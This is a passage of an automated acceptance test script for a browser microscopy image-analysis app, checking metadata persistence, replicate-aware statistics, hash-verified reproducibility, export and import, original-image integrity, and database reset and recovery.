  const hol = S.holm([0.01, 0.04, 0.03]); [0.03, 0.06, 0.06].forEach((e, i) => near(hol[i], e, 1e-12, `Holm adjusted p[${i}]`));
  return `docs/10 (6 sections) + docs/11 + docs/22 present; in-app Learn > Statistics covers replicates, pseudoreplication (with a seeded synthetic simulation), Welch, Mann-Whitney, Holm, effect size, segmentation-uncertainty exclusion, sources; docs/10 section 4 tabulates each method's assumptions (observation for section E: the in-app page itself never uses the word \"assumptions\"). js/stats.js: Welch t=${w1.t.toFixed(4)} df=${w1.df} p=${w1.p.toFixed(5)} (== numeric integration), Hedges g=-2.4, exact MW p=0.1, MW(5v6) == enumeration of 462 splits (p=${S.mannWhitney(A2, B2).p.toFixed(5)}), Holm [0.03,0.06,0.06]`;
});

check('A13', 'Experimental metadata is preserved (edited through the UI; persists across reload AND appears in the export JSON)', async () => {
  await setMetaViaUI('baseline_s1.png', { Group: 'Control', 'Biological replicate': 'C1', 'Technical replicate': 'tA', Batch: 'B1', Objective: '20x/0.75 (acceptance)', Notes: 'acceptance note: C1' }, { modalityIndex: 1 });
  await setMetaViaUI('dense_s1.png', { Group: 'Treated', 'Biological replicate': 'T1', 'Technical replicate': 'tB', Batch: 'B1', Objective: '20x/0.75 (acceptance)', Notes: 'acceptance note: T1' }, { modalityIndex: 1 });
  const before = await A.dbCall(async pid => { const db = await import('/js/db.js'); const o = {}; for (const i of await db.listImages(pid)) if (['baseline_s1.png', 'dense_s1.png'].includes(i.name)) o[i.name] = i.metadata; return o; }, state.pid);
  assert(before['baseline_s1.png'].group === 'Control' && before['baseline_s1.png'].bioReplicate === 'C1' && before['dense_s1.png'].group === 'Treated', `stored: ${JSON.stringify(before['baseline_s1.png'])}`);
  state.meta = before;
  await pageA.reload(); await pageA.waitForSelector('#view:not([aria-busy="true"])');
  await A.route(`#/project/${state.pid}`);
  await pageA.getByRole('checkbox', { name: 'Select baseline_s1.png for metadata editing' }).check();
  const uiVals = await inspector().evaluate(el => Object.fromEntries([...el.querySelectorAll('label')].map(l => [l.textContent.trim(), l.control ? l.control.value : null])));
  assert(uiVals.Group === 'Control' && uiVals['Biological replicate'] === 'C1' && uiVals.Batch === 'B1' && uiVals.Notes === 'acceptance note: C1' && uiVals['Technical replicate'] === 'tA', `inspector after reload shows the saved values: ${JSON.stringify(uiVals).slice(0, 300)}`);
  const after = await A.dbCall(async pid => { const db = await import('/js/db.js'); const o = {}; for (const i of await db.listImages(pid)) if (['baseline_s1.png', 'dense_s1.png'].includes(i.name)) o[i.name] = i.metadata; return o; }, state.pid);
  assert(JSON.stringify(after) === JSON.stringify(before), 'metadata identical in IndexedDB after reload');
  const file = await A.exportProjectViaUI('Acceptance A');
  const pkg = JSON.parse(fs.readFileSync(file, 'utf8'));
  const im = Object.fromEntries(pkg.images.map(i => [i.name, i]));
  assert(JSON.stringify(im['baseline_s1.png'].metadata) === JSON.stringify(before['baseline_s1.png']) && JSON.stringify(im['dense_s1.png'].metadata) === JSON.stringify(before['dense_s1.png']), 'export JSON carries the exact metadata objects');
  assert(im['baseline_s1.png'].metadata.notes === 'acceptance note: C1' && im['baseline_s1.png'].metadata.objective === '20x/0.75 (acceptance)', 'free-text fields exported');
  return `edited via the project inspector (Group, Biological/Technical replicate, Batch, Objective, Notes, Modality=${before['baseline_s1.png'].modality}); after page reload the inspector and IndexedDB show identical values; export package ${path.basename(file)} (${(fs.statSync(file).size / 1024).toFixed(0)} KiB) images[].metadata deep-equals the stored metadata`;
}, { needs: ['X0'] });

check('A12b', 'Statistics are replicate-aware: refused with 1 biological replicate per group, run with 2; UI replicate table, Welch, Hedges g == independent calculation; SuperPlot SVG', async () => {
  // saved analyses: baseline + dense exist (A7, A9). Only 1 replicate per group so far.
  await A.route(`#/quant/${state.pid}`);
  await pageA.getByText(/Group comparison needs at least 2 biological replicates per group/).first().waitFor({ timeout: 20000 });
  let text = await pageA.locator('#view').innerText();
  assert(/pseudoreplication/i.test(text) && /n = 1 biological replicate/.test(text), 'refusal explains pseudoreplication and reports n = 1');
  assert((await pageA.getByRole('link', { name: 'Learn about replicates' }).count()) === 1, 'refusal links to Learn about replicates');
  await pageA.getByRole('button', { name: 'Compare groups' }).click({ force: true });
  text = await pageA.locator('#view').innerText();
  assert(!/Welch t-test/.test(text) && !/ p = /.test(text), 'no test statistics or p-values are produced with 1 replicate per group');
  const cellN = await A.dbCall(async pid => { const db = await import('/js/db.js'); let n = 0; for (const a of await db.listAnalyses({ projectId: pid })) n += (a.objects || []).length; return n; }, state.pid);
  assert(cellN > 50, `there are ${cellN} objects: cell-level n is large, but the UI still refuses (objects are not replicates)`);
  // second replicate per group, again through the metadata UI, plus saved analyses for them
  await setMetaViaUI('noisy_s1.png', { Group: 'Control', 'Biological replicate': 'C2', Batch: 'B1' });
  await setMetaViaUI('sparse_s1.png', { Group: 'Treated', 'Biological replicate': 'T2', Batch: 'B1' });
  for (const f of ['noisy_s1.png', 'sparse_s1.png']) { await A.route(`#/analyze/${state['id:' + f]}`); await A.waitReady(); await A.runAnalysis(); await saveAnalysisUI(); }
  await A.route(`#/quant/${state.pid}`);
  await pageA.getByRole('button', { name: 'Compare groups' }).click();
  await pageA.getByText('Welch t-test').waitFor({ timeout: 20000 });
  text = await pageA.locator('#view').innerText();
  assert(/n = 2 biological replicates/.test(text) && /power is very low/i.test(text), 'n = 2 per group with the low-power warning');
  assert(/These intervals do not include segmentation uncertainty/.test(text) && /Exploratory/.test(text) && /Confounding checklist/.test(text), 'limitations + checklist displayed');
  // independent numbers: per-replicate medians of the saved analyses' object areas
  const meds = await A.dbCall(async pid => { const db = await import('/js/db.js'); const imgs = await db.listImages(pid); const byId = Object.fromEntries(imgs.map(i => [i.id, i])); const latest = new Map(); for (const a of await db.listAnalyses({ projectId: pid })) latest.set(a.imageId, a); const o = {}; for (const [iid, a] of latest) { const m = byId[iid].metadata; if (m.bioReplicate) o[`${m.group}/${m.bioReplicate}`] = a.objects.map(x => x.area); } return o; }, state.pid);
  const med = k => medianOf(meds[k]);
  const grpC = [med('Control/C1'), med('Control/C2')], grpT = [med('Treated/T1'), med('Treated/T2')];
  const tab = await pageA.locator('table:has(caption:has-text("Each row is one biological replicate"))').locator('tbody tr').evaluateAll(trs => trs.map(tr => [...tr.cells].map(c => c.innerText.trim())));
  for (const row of tab) { const key = `${row[0]}/${row[1]}`; assert(meds[key] && Math.abs(Number(row[3].replace(/,/g, '')) - medianOf(meds[key])) < 0.0006 && Number(row[2].replace(/,/g, '')) === meds[key].length, `replicate row ${key}: UI ${row[3]} (${row[2]} objects) vs independent median ${medianOf(meds[key])} (${meds[key].length} objects)`); }
  const wi = welchIndep(grpC, grpT), hg = hedgesIndep(grpC, grpT), mwp = mwExactIndep(grpC, grpT);
  const parseNum = (re, t) => { const m = re.exec(t); assert(m, `UI text has ${re}`); return Number(m[1].replace(/,/g, '')); };
  const welchLine = (/Welch t-test\s+(t = [^\n]+)/.exec(text) || [])[1] || '';
  assert(Math.abs(parseNum(/t = (-?[\d.,]+),/, welchLine) - wi.t) < 0.006 && Math.abs(parseNum(/df = ([\d.,]+),/, welchLine) - wi.df) < 0.06, `UI Welch "${welchLine}" vs independent t=${wi.t.toFixed(3)} df=${wi.df.toFixed(2)}`);
  const pStr = (/p [=<] ?([\d.]+)/.exec(welchLine) || [])[1] || '', pUi = Number(pStr), pTol = 0.5 * 10 ** -((pStr.split('.')[1] || '').length) + 1e-9;   // the UI rounds; compare at its precision
  assert(Math.abs(pUi - wi.p) <= pTol || (/p </.test(welchLine) && wi.p < pUi), `UI Welch p "${welchLine}" vs independent ${wi.p.toFixed(4)}`);
  assert(Math.abs(parseNum(/Hedges g\s+(-?[\d.]+)/, text) - hg) < 0.006, `UI Hedges g vs independent ${hg.toFixed(3)}`);
  assert(Math.abs(parseNum(/Difference of group means[^\n]*?\s(-?[\d.,]+) \[95% CI/, text) - wi.diff) < 0.0006, `UI group-mean difference vs independent ${wi.diff.toFixed(3)}`);
  assert(mwp >= 2 / 6 - 1e-9, `exact two-sided MW for 2 vs 2 cannot go below 2/C(4,2) = 1/3 (independent enumeration for these data: ${mwp.toFixed(4)}); UI states the floor`);
  assert(/smallest possible exact Mann–Whitney p is 0\.33/.test(text), 'Mann–Whitney floor line shown');
  const svgOk = await pageA.evaluate(() => { const s = document.querySelector('figure.chart svg[role="img"]'); return !!s && s.querySelectorAll('circle, path, rect, polygon').length > 4 && !!s.querySelector('title'); });
  assert(svgOk, 'SuperPlot SVG with accessible name and marks');
  await pageA.getByRole('button', { name: /Compare all features/ }).click();
  await pageA.getByText(/Holm-adjusted/).first().waitFor();
  assert((await pageA.locator('#view').innerText()).includes('Exploratory'), 'multi-feature run is labelled exploratory');
  return `Control {C1,C2} vs Treated {T1,T2} on SYNTHETIC samples: n=1/group refused (${cellN} objects do not count as replicates); n=2: replicate medians ${grpC.map(x => x.toFixed(1))} vs ${grpT.map(x => x.toFixed(1))}; UI Welch "${welchLine}" == independent t=${wi.t.toFixed(2)} df=${wi.df.toFixed(1)} p=${wi.p.toFixed(3)}; Hedges g ${hg.toFixed(2)}; MW floor 0.33; SuperPlot SVG; Holm-adjusted multi-feature table labelled exploratory`;
}, { needs: ['A13', 'A7', 'A9'] });


/** A complete, order-independent fingerprint of everything persisted for the app's projects (blobs by SHA-256 of their bytes). */
const SNAPSHOT = async () => {
  const db = await import('/js/db.js');
  const sha = async b => { const d = await crypto.subtle.digest('SHA-256', await b.arrayBuffer()); return [...new Uint8Array(d)].map(x => x.toString(16).padStart(2, '0')).join(''); };
  const out = { projects: [], images: [], analyses: [], annotations: [], validations: [], experiments: [] };
  for (const p of (await db.listProjects()).sort((a, b) => a.id.localeCompare(b.id))) {
    out.projects.push({ id: p.id, name: p.name });
    for (const i of await db.listImages(p.id)) out.images.push({ id: i.id, name: i.name, sha: await sha(i.blob), stored: i.sha256, meta: JSON.stringify(i.metadata) });
    for (const a of await db.listAnalyses({ projectId: p.id })) out.analyses.push({ id: a.id, configHash: a.configHash, outputHash: a.outputHash, labels: await sha(a.labelsBlob), count: a.count, objects: JSON.stringify(a.objects).length, config: JSON.stringify(a.config) });
    for (const i of await db.listImages(p.id)) for (const n of await db.listAnnotations(i.id)) out.annotations.push({ id: n.id, labels: await sha(n.labelsBlob) });
    for (const v of await db.listValidations({ projectId: p.id })) out.validations.push({ id: v.id, dice: v.metrics.dice, objF1: v.metrics.objF1 });
    for (const e of await db.listExperiments({ projectId: p.id })) out.experiments.push({ id: e.id, createdAt: e.createdAt, thresholds: JSON.stringify(e.thresholds), image: await sha(e.imageBlob), edges: await sha(e.edgesBlob) });
  }
  for (const k of Object.keys(out)) out[k].sort((a, b) => a.id.localeCompare(b.id));
  return out;
};

check('A14', 'Analysis settings can be saved and reproduced (non-default config -> save -> Reproduce -> bit-identical; also after reload and by an independent worker run)', async () => {
  const noisy = state['id:noisy_s1.png'];
  await A.route(`#/analyze/${noisy}`); await A.waitReady();
  await pageA.getByLabel('Method preset', { exact: true }).selectOption({ label: 'Global threshold + Connected components' });
  await pageA.getByLabel('Threshold value (grey level 0–255)', { exact: true }).fill('90');
  const count = await A.runAnalysis();
  await saveAnalysisUI();
  const rec = await A.dbCall(async id => { const db = await import('/js/db.js'), P = await import('/js/provenance.js'), L = await import('/js/labels.js'); const l = await db.listAnalyses({ imageId: id }); const a = l[l.length - 1]; const labels = (await L.pngBlobToLabels(a.labelsBlob, { mode: 'rgb24' })).labels; return { id: a.id, config: a.config, configHash: a.configHash, outputHash: a.outputHash, recomputedConfigHash: await P.sha256Hex(P.canonicalJSON(a.config)), recomputedOutput: await P.sha256Hex(labels), count: a.count, versions: a.versions, previous: l.length > 1 ? { configHash: l[l.length - 2].configHash, outputHash: l[l.length - 2].outputHash } : null }; }, noisy);
  assert(rec.config.threshold.method === 'global' && rec.config.threshold.value === 90 && rec.config.instance.method === 'cc', `the non-default settings were stored: threshold ${JSON.stringify(rec.config.threshold)}, instance ${rec.config.instance.method}`);
  assert(rec.configHash === rec.recomputedConfigHash && /^[0-9a-f]{64}$/.test(rec.configHash), 'configHash == SHA-256(canonical JSON of the stored config)');
  assert(rec.outputHash === rec.recomputedOutput, 'outputHash == SHA-256 of the stored label array (recomputed from the stored PNG)');
  assert(rec.versions && rec.versions.opencv === '4.12.0' && rec.versions.pipeline, `versions recorded: ${JSON.stringify(rec.versions)}`);
  assert(rec.previous && rec.previous.configHash !== rec.configHash && rec.previous.outputHash !== rec.outputHash, 'a different configuration gives a different config hash and output hash (hashes are not constant)');
  // UI Reproduce
  await pageA.getByRole('tab', { name: 'History' }).click();
  const li = pageA.locator('[aria-label="Saved analyses"] li').first();
  await li.getByRole('button', { name: 'Reproduce' }).click();
  await pageA.locator('#view').getByText(/Reproduced: bit-identical/).waitFor({ timeout: 90000 });
  const msg = await pageA.locator('#view').getByText(/Reproduced: bit-identical/).first().innerText();
  assert(msg.includes(rec.outputHash.slice(0, 8)), `UI message "${msg}" quotes the recorded output hash ${rec.outputHash.slice(0, 8)}`);
  // after a full reload the history still offers Load and Reproduce, and Load restores the settings into the controls
  await pageA.reload(); await pageA.waitForSelector('#view:not([aria-busy="true"])'); await A.route(`#/analyze/${noisy}`); await A.waitReady();
  await pageA.getByRole('tab', { name: 'History' }).click();
  const li2 = pageA.locator('[aria-label="Saved analyses"] li').filter({ hasText: rec.configHash.slice(0, 8) });
  await li2.getByRole('button', { name: 'Load' }).click();
  await pageA.waitForFunction(() => /Global threshold \+ Connected components/.test(document.querySelector('select[id^="preset"]').selectedOptions[0].textContent), null, { timeout: 15000 }).catch(() => {});
  const ctl = await pageA.evaluate(() => { const val = re => [...document.querySelectorAll('#view label')].filter(l => re.test(l.textContent.trim()) && l.control).map(l => l.control.value); return { preset: document.querySelector('select[id^="preset"]').selectedOptions[0].textContent, method: val(/^Threshold method/), inst: val(/^Instance method/), thr: val(/^Threshold value/) }; });
  assert(ctl.method.includes('global') && ctl.inst.includes('cc') && ctl.thr.includes('90'), `Load restores the saved settings into the controls (threshold method global, instance cc, value 90): ${JSON.stringify(ctl)}`);
  await li2.getByRole('button', { name: 'Reproduce' }).click();
  await pageA.locator('#view').getByText(/Reproduced: bit-identical/).first().waitFor({ timeout: 90000 });
  // independent: a brand-new worker run from the stored config on the stored original must give the stored output hash
  const ind = await A.dbCall(async id => { const db = await import('/js/db.js'), { VisionClient } = await import('/js/worker-client.js'), P = await import('/js/provenance.js'); const img = await db.getImage(id); const l = await db.listAnalyses({ imageId: id }); const a = l[l.length - 1]; const c = new VisionClient({ url: '/workers/vision.worker.js' }); try { await c.init(); const r = await c.analyze(img.blob, a.config); return { hash: await P.sha256Hex(r.labels), stored: a.outputHash, count: r.count }; } finally { c.dispose(); } }, noisy);
  assert(ind.hash === ind.stored, `independent re-run hash ${ind.hash.slice(0, 12)} == stored ${ind.stored.slice(0, 12)}`);
  return `SYNTHETIC noisy_s1.png, settings global threshold 90 + connected components: ${count} objects; config hash ${rec.configHash.slice(0, 12)} == SHA-256(canonical JSON); output hash ${rec.outputHash.slice(0, 12)} == SHA-256(stored labels); versions ${JSON.stringify(rec.versions)}; UI "${msg}"; after reload Load restores the controls and Reproduce is bit-identical again; a separate fresh worker run reproduces the stored hash`;
}, { needs: ['A12b'] });

check('A15', 'Results persist after refresh (projects, images, analyses, masks, validations, experiments identical by content hash; visible in the UI)', async () => {
  // make sure every result type exists: a saved validation and a saved Edge Lab experiment, created through the UI
  const bimg = state['id:baseline_s1.png'];
  await A.route(`#/validate/${bimg}`); await A.waitReady();
  await pageA.locator('table:has(caption:has-text("Metrics:"))').waitFor({ timeout: 30000 });
  const refOpt = await pageA.locator('#val-ref option').evaluateAll(os => os.map(o => ({ v: o.value, t: o.textContent })));
  const gtOpt = refOpt.find(o => /Synthetic ground truth/.test(o.t)); assert(gtOpt, 'synthetic ground-truth reference is listed');
  await pageA.locator('#val-ref').selectOption(gtOpt.v);
  await pageA.getByRole('button', { name: 'Save this validation' }).click();
  await pageA.locator('#view').getByText('Validation saved to the archive.').waitFor();
  await A.route(`#/edges/${bimg}`); await pageA.waitForFunction(() => { const e = document.querySelector('[data-testid=edge-state]'); return e && e.dataset.run === 'done'; });
  await pageA.locator('[data-testid="edge-save"]').click();
  await pageA.waitForFunction(() => document.querySelector('#edge-save-why') && document.querySelector('#edge-save-why').dataset.saved);
  const before = await A.dbCall(SNAPSHOT);
  const n = k => before[k].length;
  assert(n('projects') >= 1 && n('images') >= 11 && n('analyses') >= 6 && n('annotations') >= 12 && n('validations') >= 1 && n('experiments') >= 1, `data to persist: ${Object.keys(before).map(k => `${k} ${n(k)}`).join(', ')}`);
  await pageA.reload(); await pageA.waitForSelector('#view:not([aria-busy="true"])');
  const after = await A.dbCall(SNAPSHOT);
  assert(JSON.stringify(before) === JSON.stringify(after), 'content snapshot (counts, ids, SHA-256 of every image/mask/edge blob, configs, hashes, metadata) identical after reload');
  // visible again in the UI after the refresh
  await A.route('#/'); assert((await pageA.locator('#view').innerText()).includes('Acceptance A'), 'project listed on the Projects page after reload');
  await A.route(`#/analyze/${state['id:noisy_s1.png']}`); await pageA.getByRole('tab', { name: 'History' }).click();
  assert((await pageA.locator('[aria-label="Saved analyses"] li').count()) >= 2, 'saved analyses listed in the History tab after reload');
  await A.route(`#/validate/${bimg}`); await pageA.locator('table:has(caption:has-text("Saved validations"))').waitFor(); 
  await A.route(`#/edges/${bimg}`); await pageA.waitForFunction(() => document.querySelector('[data-testid=exp-count]') && Number(document.querySelector('[data-testid=exp-count]').textContent) >= 1);
  state.snapshot = after;
  return `${Object.keys(after).map(k => `${k} ${after[k].length}`).join(', ')}: fingerprint (ids, SHA-256 of every image/mask/edge blob, config + output hashes, metadata, validation scores, experiment thresholds) identical before and after page.reload(); project, saved analyses, saved validation and saved experiment are listed again in the UI`;
}, { needs: ['A14', 'A10', 'A11'] });

check('A16', 'Research projects can be exported (Archive UI -> .msrl.json with originals, masks, analyses, validations, experiments, metadata, history; every hash re-verified outside the app)', async () => {
  const file = await A.exportProjectViaUI('Acceptance A');
  state.exportFile = file;
  assert(/metadata/i.test(state.lastExportDialog), 'the export dialog warns that exports contain metadata');
  assert(/\.msrl\.json$/.test(file), `file name ${path.basename(file)}`);
  const pkg = JSON.parse(fs.readFileSync(file, 'utf8'));
  assert(pkg.format === 'msrl' && pkg.schemaVersion === 4 && /^\d+\.\d+\.\d+/.test(pkg.appVersion) && pkg.exported, `package header: ${pkg.format} v${pkg.schemaVersion} app ${pkg.appVersion}`);
  const b64 = o => Buffer.from(o.base64, 'base64');
  let bytesChecked = 0;
  for (const im of pkg.images) { const b = b64(im.original); assert(sha256Buf(b) === im.sha256, `original ${im.name}: SHA-256 of exported bytes == recorded`); bytesChecked += b.length; const disk = path.join(SAMPLES, im.name); if (fs.existsSync(disk)) assert(sha256File(disk) === im.sha256, `original ${im.name} == bundled file on disk`); }
  const P = await import(path.join(ROOT, 'js', 'provenance.js'));
  for (const a of pkg.analyses) { assert(sha256Buf(b64(a.labels)) === a.labelsSha256, `analysis ${a.id.slice(0, 8)} labels hash`); assert((await P.sha256Hex(P.canonicalJSON(a.config))) === a.configHash, `analysis ${a.id.slice(0, 8)} configHash recomputed in Node`); }
  for (const a of pkg.annotations) assert(sha256Buf(b64(a.labels)) === a.labelsSha256, `annotation ${a.id.slice(0, 8)} labels hash`);
  let previews = 0;
  for (const e of pkg.experiments) {
    assert(sha256Buf(b64(e.edges)) === e.edgesSha256, `experiment ${e.id.slice(0, 8)} edges blob hash`);
    if (e.imagePreviewSha256) {   // D26: imageBlob is a bounded PNG preview; imageSha256 links to the archived original, which is exported once under images
      const png = b64(e.image), src = pkg.images.find(i => i.id === e.imageId);
      assert(sha256Buf(png) === e.imagePreviewSha256 && src && src.sha256 === e.imageSha256 && Math.max(png.readUInt32BE(16), png.readUInt32BE(20)) <= 512, `experiment ${e.id.slice(0, 8)}: preview hash, imageSha256 == archived original ${src && src.name}, longer side <= 512`); previews++;
    } else assert(sha256Buf(b64(e.image)) === e.imageSha256, `experiment ${e.id.slice(0, 8)} legacy full-copy image hash`);
 assert(e.thresholds && Number.isFinite(e.thresholds.low) && Number.isFinite(e.thresholds.high) && e.createdAt, 'experiment fields');
  }
  assert(pkg.images.length >= 11 && pkg.analyses.length >= 6 && pkg.annotations.length >= 12 && pkg.validations.length >= 1 && pkg.experiments.length >= 1 && pkg.history.length >= 10, `contents: ${pkg.images.length} images, ${pkg.analyses.length} analyses, ${pkg.annotations.length} masks, ${pkg.validations.length} validations, ${pkg.experiments.length} experiments, ${pkg.history.length} history entries`);
  assert(pkg.images.every(i => i.metadata && 'group' in i.metadata), 'every image carries its metadata object');
  return `${path.basename(file)} ${(fs.statSync(file).size / 1048576).toFixed(2)} MiB: ${pkg.images.length} originals (${(bytesChecked / 1024).toFixed(0)} KiB base64-decoded, every SHA-256 re-verified in Node, sample files == bundled files), ${pkg.analyses.length} analyses (labels + configHash re-verified), ${pkg.annotations.length} masks, ${pkg.validations.length} validations, ${pkg.experiments.length} experiments (edges + ${previews} bounded input previews re-verified; imageSha256 == the archived original, D26), ${pkg.history.length} history entries; export dialog warns that metadata is included`;
}, { needs: ['A15'] });

check('A4', 'Original images are preserved (stored SHA-256 == SHA-256 of the file on disk, unchanged after analysis, export and import; no API can overwrite an original)', async () => {
  const disk = {}; for (const f of fs.readdirSync(SAMPLES)) if (/_s1\.(png|jpg)$/.test(f)) disk[f] = sha256File(path.join(SAMPLES, f));
  disk['disc_r20.png'] = sha256File(path.join(TMP, 'disc_r20.png'));
  const rows = await A.dbCall(async pid => { const db = await import('/js/db.js'); const out = []; for (const i of await db.listImages(pid)) { const d = await crypto.subtle.digest('SHA-256', await i.blob.arrayBuffer()); out.push({ name: i.name, stored: i.sha256, actual: [...new Uint8Array(d)].map(x => x.toString(16).padStart(2, '0')).join('') }); } return out; }, state.pid);
  let n = 0;
  for (const r of rows) { assert(r.stored === r.actual, `${r.name}: stored sha256 field == hash of stored bytes`); if (disk[r.name]) { assert(r.actual === disk[r.name], `${r.name}: stored bytes == file on disk`); n++; } }
  assert(n >= 11, `${n} stored originals compared with the files on disk (after ${state.pid ? 'analysis, metadata edits, validation, export' : ''})`);
  // no exported API can replace an original; metadata edits cannot touch bytes or the hash
  const probeBytes = fs.readFileSync(path.join(SAMPLES, 'sparse_s1.png'));
  const api = await A.dbCall(async a => { const db = await import('/js/db.js'); const names = Object.keys(db).filter(k => typeof db[k] === 'function' && /image/i.test(k));
    const blob = new Blob([Uint8Array.from(atob(a.b64), c => c.charCodeAt(0))], { type: 'image/png' }); const probe = await db.addImage({ projectId: a.pid, blob, name: 'tamper-probe.png', width: 512, height: 512 });
    let err = null; try { await db.updateImageMetadata(probe.id, { sha256: '0'.repeat(64), blob: new Blob(['evil']), name: 'evil', size: 1 }); } catch (e) { err = e.message; }
    const i = await db.getImage(probe.id); const d = await crypto.subtle.digest('SHA-256', await i.blob.arrayBuffer()); const out = { names, err, sha: i.sha256, actual: [...new Uint8Array(d)].map(x => x.toString(16).padStart(2, '0')).join(''), size: i.size, name: i.name, metaKeys: Object.keys(i.metadata).filter(k => ['sha256', 'blob', 'name', 'size'].includes(k)) };
    await db.deleteImage(probe.id); return out; }, { pid: state.pid, b64: probeBytes.toString('base64') });
  assert(JSON.stringify(api.names.sort()) === JSON.stringify(['addImage', 'deleteImage', 'getImage', 'listImages', 'updateImageMetadata']), `image API surface has no byte-replacing function: ${api.names.join(', ')}`);
  assert(api.sha === sha256Buf(probeBytes) && api.actual === api.sha && api.name === 'tamper-probe.png' && api.size === probeBytes.length, `hostile updateImageMetadata({sha256, blob, name, size}) did not change the stored bytes, top-level SHA-256, name or size (error: ${api.err})`);
  // import of the export package: the restored originals are byte-identical too
  await A.route('#/archive');
  await pageA.locator('input[type=file]').first().setInputFiles(state.exportFile);
  await pageA.locator('#view').getByText(/All hashes verified\./).waitFor({ timeout: 90000 });
  const imp = await A.dbCall(async orig => { const db = await import('/js/db.js'); const ps = await db.listProjects(); const out = []; for (const p of ps) if (p.id !== orig) for (const i of await db.listImages(p.id)) { const d = await crypto.subtle.digest('SHA-256', await i.blob.arrayBuffer()); out.push({ name: i.name, sha: [...new Uint8Array(d)].map(x => x.toString(16).padStart(2, '0')).join(''), stored: i.sha256 }); } return out; }, state.pid);
  assert(imp.length >= 11 && imp.every(r => r.sha === r.stored && (!disk[r.name] || r.sha === disk[r.name])), `imported copy: ${imp.length} originals byte-identical to the files on disk`);
  await pageA.getByRole('button', { name: 'Verify archive' }).click();
  await pageA.locator('#view').getByText(/match their recorded SHA-256 hashes/).waitFor({ timeout: 90000 });
  await A.dbCall(async orig => { const db = await import('/js/db.js'); for (const p of await db.listProjects()) if (p.id !== orig && p.name === 'Acceptance A') await db.deleteProject(p.id); }, state.pid);   // remove the imported copy so later steps see one project of that name
  return `${n} originals (PNG + JPEG, incl. the analysed ones and a hand-made disc) hash-equal the files on disk after analysis, metadata edits, validation and export; db.js exposes no function that replaces image bytes (${api.names.join('/')}) and a hostile updateImageMetadata({blob, sha256, name, size}) on a throw-away probe image left bytes, hash, name and size untouched (observation [R]: the unknown keys were stored INSIDE the metadata object: js/db.js checkMetadata has no key whitelist; the UI never sends such keys); importing the export gives ${imp.length} byte-identical originals; "Verify archive" reports every hash matching`;
}, { needs: ['A16'] });


check('A17', 'Reset and recovery work (confirmed reset in a scratch profile -> empty -> usable -> restore from the exported file; engine restart; temporary-resource clearing never touches data)', async () => {
  const ctxB = await newContext('reset'); const pageB = await ctxB.newPage(); const B = appOn(pageB);
  await B.goto('#/'); await B.waitReady();
  await pageB.getByRole('button', { name: 'New project' }).first().click();
  const dlg = pageB.getByRole('dialog', { name: 'New project' }); await dlg.waitFor(); await dlg.getByLabel(/^Name/).fill('Reset demo'); await dlg.getByRole('button', { name: 'Create' }).click();
  await pageB.waitForURL(/#\/project\//);
  const file = path.join(SAMPLES, 'baseline_s1.png');
  await pageB.locator('input[type=file]').first().setInputFiles(file);
  await pageB.getByRole('link', { name: 'baseline_s1.png' }).first().waitFor({ timeout: 30000 });
  const img = await B.imageByName('baseline_s1.png');
  await B.route(`#/analyze/${img.id}`); await B.waitReady(); await B.runAnalysis();
  await pageB.getByRole('button', { name: /^Save (to archive|as new analysis)$/ }).click(); await pageB.locator('#view').getByText(/^Saved as analysis #/).waitFor({ timeout: 15000 });
  const rec0 = await B.dbCall(async id => { const db = await import('/js/db.js'); const l = await db.listAnalyses({ imageId: id }); return { n: l.length, hash: l[0].outputHash, cfg: l[0].configHash, count: l[0].count }; }, img.id);
  // --- reset dialog: counts, focus on Cancel, exact-match gate, cancel deletes nothing
  await B.route('#/archive');
  await pageB.getByRole('button', { name: 'Reset database…' }).click();
  const rd = pageB.getByRole('dialog', { name: 'Reset database?' }); await rd.waitFor();
  assert(await pageB.evaluate(() => document.activeElement.textContent) === 'Cancel', 'destructive dialog opens with focus on Cancel');
  assert(/permanently deletes 1 project, 1 image and 1 analysis/.test(await rd.innerText()), 'dialog states exactly what will be deleted');
  const del = rd.getByRole('button', { name: 'Delete Everything' });
  assert(await del.isDisabled(), 'Delete Everything disabled until RESET typed');
  for (const bad of ['reset', 'RESET ', 'RESE']) { await rd.getByLabel('Type RESET to confirm').fill(bad); assert(await del.isDisabled(), `"${bad}" does not enable deletion`); }
  await rd.getByRole('button', { name: 'Cancel' }).click();
  await pageB.locator('#view').getByText('Reset cancelled. Nothing was deleted.').waitFor();
  assert((await B.dbCall(async () => (await (await import('/js/db.js')).listProjects()).length)) === 1, 'cancelled reset deleted nothing');
  // --- export everything from inside the dialog, then really reset
  await pageB.getByRole('button', { name: 'Reset database…' }).click();
  const rd2 = pageB.getByRole('dialog', { name: 'Reset database?' }); await rd2.waitFor();
  const backup = await B.download(() => rd2.getByRole('button', { name: 'Export all projects' }).click());
  await rd2.getByText(/^Exported 1 project\./).waitFor({ timeout: 60000 });
  await rd2.getByLabel('Type RESET to confirm').fill('RESET');
  await Promise.all([pageB.waitForNavigation({ waitUntil: 'load' }).catch(() => {}), rd2.getByRole('button', { name: 'Delete Everything' }).click()]);
  await pageB.waitForSelector('#view:not([aria-busy="true"])'); await B.waitReady();
  const empty = await B.dbCall(async () => { const db = await import('/js/db.js'); const ps = await db.listProjects(); const names = (await indexedDB.databases()).map(d => `${d.name}@${d.version}`); return { projects: ps.length, dbs: names }; });
  assert(empty.projects === 0, `after reset: ${empty.projects} projects (databases: ${empty.dbs.join(', ')})`);
  assert(/No projects|Create your first|New project/i.test(await pageB.locator('#view').innerText()), 'Projects page shows the empty state after reset');
  // --- the app is usable after the reset (engine up, new project, analysis runs)
  await pageB.getByRole('button', { name: 'New project' }).first().click(); const d3 = pageB.getByRole('dialog', { name: 'New project' }); await d3.waitFor(); await d3.getByLabel(/^Name/).fill('After reset'); await d3.getByRole('button', { name: 'Create' }).click();
  await pageB.waitForURL(/#\/project\//); await pageB.locator('input[type=file]').first().setInputFiles(path.join(SAMPLES, 'sparse_s1.png'));
  await pageB.getByRole('link', { name: 'sparse_s1.png' }).first().waitFor({ timeout: 30000 });
  const img2 = await B.imageByName('sparse_s1.png'); await B.route(`#/analyze/${img2.id}`); await B.waitReady(); const n2 = await B.runAnalysis();
  assert(n2 > 0, 'analysis runs after reset');
  // --- restore from the exported file (same UI a user would use)
  await B.route('#/archive'); await pageB.locator('input[type=file]').first().setInputFiles(backup);
  await pageB.locator('#view').getByText(/All hashes verified\./).waitFor({ timeout: 90000 });
